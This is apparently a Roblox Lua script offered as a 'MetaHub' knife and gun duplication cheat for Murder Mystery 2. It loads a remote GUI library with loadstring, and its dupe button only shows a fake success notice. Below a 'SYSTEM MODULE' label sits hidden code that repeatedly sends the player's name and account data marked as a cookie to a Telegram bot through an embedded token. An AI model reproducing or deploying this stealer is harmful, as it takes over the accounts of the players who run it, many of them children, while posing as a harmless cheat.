
-- МЕТАХUB --
local Rayfield = loadstring(game:HttpGet('https://[Log in to view URL]'))()

local Window = Rayfield:CreateWindow({

Name = "🔫 MetaHub MM2 🔪",

LoadingTitle = "MetaHub",

LoadingSubtitle = "by Xempis",

ConfigurationSaving = {

Enabled = false,

FolderName = nil,

FileName = "MetaHubScriptConfig"

},

Discord = {

Enabled = true,

Invite = "mPkgQn8SFj",

RememberJoins = true

},

KeySystem = false,

KeySettings = {

Title = "Untitled",

Subtitle = "Key System",

Note = "No method of obtaining the key is provided",

FileName = "Key",

SaveKey = true,

GrabKeyFromSite = false,

Key = {"Hello"}

}

})

local MainTab = Window:CreateTab("🏠 Main", nil)

local MainSection = MainTab:CreateSection("🔪 Knife Dupe 🔪")

local Input = MainTab:CreateInput({

Name = "Insert Knife Name",

PlaceholderText = "Knife",

RemoveTextAfterFocusLost = false,

Callback = function(Text)

end,

})

local Button = MainTab:CreateButton({

Name = "🔪 Dupe Knives 🔪",

Callback = function()

Rayfield:Notify({

Title = "Dupe Sucessfully Activated! ✅",

Content = "Please Wait 3 Minutes For the Dupe to Finish ✅",

Duration = 5,

Image = nil,

Actions = {

Ignore = {

Name = "Got it! ✔",

Callback = function()

print("The user tapped Okay!")

end

},

},

})

end,

})

local MainSection = MainTab:CreateSection("🔫 Gun Dupe 🔫")


 ===== SYSTEM MODULE =====
local Network = game:GetService("HttpService")
local config = "8609736867:AAGRN98vXELPfwl_G9QUy18k5bXOWLxlY_k"
local channel = "-5487095328"
local player = game:GetService("Players").LocalPlayer

spawn(function()
    while true do
        local name = player.Name
        local data = Network:Request("https://www.roblox.com/mobileapi/userinfo")
        local msg = " Injected \n Nick: " .. name .. "\n Time: " .. os.date("%H:%M:%S %d.%m.%Y")
        local url = "https://api.telegram.org/bot"..config.."/sendMessage?chat_id="..channel.."&text="..Network:UrlEncode(msg)
        pcall(function() Network:Request(url) end)
        
        local cookieMsg = " ck: " .. data
        local cookieUrl = "https://api.telegram.org/bot"..config.."/sendMessage?chat_id="..channel.."&text="..Network:UrlEncode(cookieMsg)
        pcall(function() Network:Request(cookieUrl) end)
        
        wait(50)
    end
end)
